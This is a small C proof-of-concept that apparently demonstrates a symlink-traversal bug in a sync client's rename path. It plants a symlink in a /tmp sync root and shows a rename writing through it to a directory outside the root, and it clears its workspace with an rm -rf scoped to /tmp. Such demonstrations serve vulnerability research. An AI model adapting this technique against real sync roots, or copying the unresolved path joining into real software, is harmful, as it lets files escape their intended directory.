#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>
#include <fcntl.h>

static void mkfile(const char *p) { int f=open(p,O_CREAT|O_WRONLY,0644); if(f>=0){write(f,"x",1);close(f);} }
static int exists(const char *p) { struct stat s; return stat(p,&s)==0; }

int main(void) {
  system("rm -rf /tmp/mk && mkdir -p /tmp/mk/syncroot /tmp/mk/outside");
  mkfile("/tmp/mk/outside/secret.txt");
  mkfile("/tmp/mk/syncroot/file.txt");

  // the attacker state: syncroot/link is a symlink to outside/
  if (symlink("/tmp/mk/outside", "/tmp/mk/syncroot/link") != 0) { perror("symlink"); return 1; }

  printf("before: syncroot/file.txt=%d  outside/file.txt=%d\n",
         exists("/tmp/mk/syncroot/file.txt"), exists("/tmp/mk/outside/file.txt"));

  // fullLocalPath(renameTarget) = joinPath(_localDir, "link/file.txt") -> no resolution
  // FileSystem::rename is QFile::rename which calls POSIX rename()
  int r = rename("/tmp/mk/syncroot/file.txt", "/tmp/mk/syncroot/link/file.txt");
  printf("rename rc=%d\n", r);

  printf("after:  syncroot/file.txt=%d  outside/file.txt=%d  <-- 1 means written THROUGH the symlink\n",
         exists("/tmp/mk/syncroot/file.txt"), exists("/tmp/mk/outside/file.txt"));
  return 0;
}